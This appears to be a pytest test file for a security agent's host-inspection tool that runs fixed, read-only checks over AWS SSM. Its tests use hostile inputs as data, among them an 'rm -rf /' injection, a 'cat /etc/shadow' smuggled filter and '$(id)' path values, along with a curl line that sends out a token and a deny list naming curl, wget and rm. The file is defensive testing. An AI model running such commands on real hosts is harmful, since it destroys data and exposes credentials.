from __future__ import annotations

import pytest
import yaml
from mcp.server.mcpserver.exceptions import ToolError

from security_agent.tools import host
from security_agent.tools.host import CHECKS, DAYS, inspect_host

INSTANCE = "i-0123456789abcdef0"
CMD = "0b1c2d3e-4f50-6172-8394-a5b6c7d8e9f0"


@pytest.fixture(autouse=True)
def configured(monkeypatch):
    monkeypatch.setenv("SECURITY_AGENT_INSPECT_INSTANCES", INSTANCE)
    monkeypatch.setenv("SECURITY_AGENT_WEB_ROOTS", "/var/www,/srv/app")
    monkeypatch.setattr(host, "_sleep", lambda s: None)


def _send(ssm, check="recent_web_files", root="/var/www", days="7", nf=""):
    ssm.add_response("send_command", {"Command": {"CommandId": CMD}}, {
        "InstanceIds": [INSTANCE], "DocumentName": "SecurityAgent-HostInspect",
        "Parameters": {"check": [check], "webRoot": [root], "days": [days], "nameFilter": [nf]},
        "TimeoutSeconds": 60, "Comment": f"security-agent inspect_host {check}"})


def test_runs_fixed_check_and_redacts(aws):
    ssm = aws.stub("ssm")
    _send(ssm)
    ssm.add_client_error("get_command_invocation", service_error_code="InvocationDoesNotExist")
    ssm.add_response("get_command_invocation", {"Status": "InProgress"})
    out = ("## check=recent_web_files\n"
           "2026-03-15T03:00 www-data:www-data 644 812 /var/www/html/wp-content/uploads/2026/03/x.php\n"
           "curl http://203.0.113.9/?token=abcdef123456\n")
    ssm.add_response("get_command_invocation", {"Status": "Success", "ResponseCode": 0, "StandardOutputContent": out})
    res = inspect_host(INSTANCE, "recent_web_files", web_root=None, days="7", name_filter=None, aws=aws)
    assert res.status == "Success" and res.exit_code == 0 and res.command_id == CMD
    assert "uploads/2026/03/x.php" in res.lines[1]
    assert "203.0.113.9" not in res.lines[2] and "abcdef123456" not in res.lines[2]
    assert res.truncated is False
    aws.assert_done()


def test_packages_with_filter_and_second_root(aws):
    ssm = aws.stub("ssm")
    _send(ssm, check="packages", root="/srv/app", nf="php")
    ssm.add_response("get_command_invocation", {"Status": "Success", "ResponseCode": 0,
                                                "StandardOutputContent": "php7.4\t7.4.10-1\n"})
    res = inspect_host(INSTANCE, "packages", web_root="/srv/app", days="7", name_filter="php", aws=aws)
    assert res.lines == ["php7.4\t7.4.10-1"]


@pytest.mark.parametrize("kwargs,code", [
    ({"instance_id": "i-0aaaaaaaaaaaaaaaa"}, "PERMISSION_DENIED"),      # not in the operator's list
    ({"instance_id": "i-0123; rm -rf /"}, "PERMISSION_DENIED"),
    ({"check": "shell"}, "INVALID_INPUT"),
    ({"days": "365"}, "INVALID_INPUT"),
    ({"web_root": "/etc"}, "PERMISSION_DENIED"),
    ({"name_filter": "php'; cat /etc/shadow"}, "INVALID_INPUT"),
])
def test_rejects_before_calling_aws(kwargs, code):
    args = {"instance_id": INSTANCE, "check": "processes", "web_root": None, "days": "7", "name_filter": None} | kwargs
    with pytest.raises(ToolError, match=code):
        inspect_host(args.pop("instance_id"), args.pop("check"), **args,
                     aws=lambda s: (_ for _ in ()).throw(AssertionError("AWS must not be called")))


def test_off_unless_configured(monkeypatch):
    monkeypatch.delenv("SECURITY_AGENT_INSPECT_INSTANCES")
    with pytest.raises(ToolError, match="NOT_CONFIGURED"):
        inspect_host(INSTANCE, "processes", web_root=None, days="7", name_filter=None, aws=lambda s: None)


def test_output_caps(aws):
    ssm = aws.stub("ssm")
    _send(ssm, check="processes")
    big = "\n".join(f"root {i} 1 10 php-fpm php-fpm: pool www" for i in range(1000))
    ssm.add_response("get_command_invocation", {"Status": "Success", "ResponseCode": 0, "StandardOutputContent": big})
    res = inspect_host(INSTANCE, "processes", web_root=None, days="7", name_filter=None, aws=aws)
    assert len(res.lines) == host.MAX_LINES and res.truncated


def test_failed_status_carries_stderr(aws):
    ssm = aws.stub("ssm")
    _send(ssm, check="cron")
    ssm.add_response("get_command_invocation", {"Status": "Failed", "ResponseCode": 2, "StandardOutputContent": "",
                                                "StandardErrorContent": "grep: /etc/cron.d/x: Permission denied"})
    res = inspect_host(INSTANCE, "cron", web_root=None, days="7", name_filter=None, aws=aws)
    assert res.status == "Failed" and res.lines[-1].startswith("## stderr: grep")


def test_undeliverable_is_not_found(aws):
    ssm = aws.stub("ssm")
    _send(ssm, check="cron")
    ssm.add_response("get_command_invocation", {"Status": "Undeliverable"})
    with pytest.raises(ToolError, match="NOT_FOUND"):
        inspect_host(INSTANCE, "cron", web_root=None, days="7", name_filter=None, aws=aws)


def test_missing_document_and_permission(aws):
    ssm = aws.stub("ssm")
    ssm.add_client_error("send_command", service_error_code="InvalidDocument")
    with pytest.raises(ToolError, match="NOT_CONFIGURED: SSM document"):
        inspect_host(INSTANCE, "cron", web_root=None, days="7", name_filter=None, aws=aws)
    ssm.add_client_error("send_command", service_error_code="AccessDeniedException")
    with pytest.raises(ToolError, match="PERMISSION_DENIED"):
        inspect_host(INSTANCE, "cron", web_root=None, days="7", name_filter=None, aws=aws)


def test_timeout(aws, monkeypatch):
    monkeypatch.setattr(host, "MAX_WAIT_SECONDS", 4.0)
    ssm = aws.stub("ssm")
    _send(ssm, check="cron")
    for _ in range(2):
        ssm.add_response("get_command_invocation", {"Status": "InProgress"})
    with pytest.raises(ToolError, match="TIMEOUT"):
        inspect_host(INSTANCE, "cron", web_root=None, days="7", name_filter=None, aws=aws)


def test_ssm_document_matches_tool_contract():
    doc = yaml.safe_load(open("deploy/ssm/host-inspect.yaml"))
    params = doc["parameters"]
    assert tuple(params["check"]["allowedValues"]) == CHECKS
    assert tuple(params["days"]["allowedValues"]) == DAYS
    import re
    root_pat = re.compile(params["webRoot"]["allowedPattern"])
    assert root_pat.match("/var/www") and root_pat.match("/srv/app") and root_pat.match("/var/www/html")
    for bad in ["/etc", "/var/www/../etc", "/var/www;id", "/var/www/$(id)", "/var/www html", "/"]:
        assert not root_pat.match(bad), bad
    nf = re.compile(params["nameFilter"]["allowedPattern"])
    assert nf.match("") and nf.match("php7.4") and not nf.match("a;b") and not nf.match("$(id)")
    assert params["webRoot"]["allowedPattern"] == host._WEB_ROOT.pattern
    script = doc["mainSteps"][0]["inputs"]["runCommand"][0]
    # every parameter lands inside single quotes; patterns above exclude quotes
    for name in params:
        assert f"'{{{{ {name} }}}}'" in script
    # nothing in the script writes: no redirections to files, no rm/mv/chmod/curl/wget
    for verb in [" rm ", " mv ", "chmod ", "chown ", "curl ", "wget ", "> /", ">>"]:
        assert verb not in script
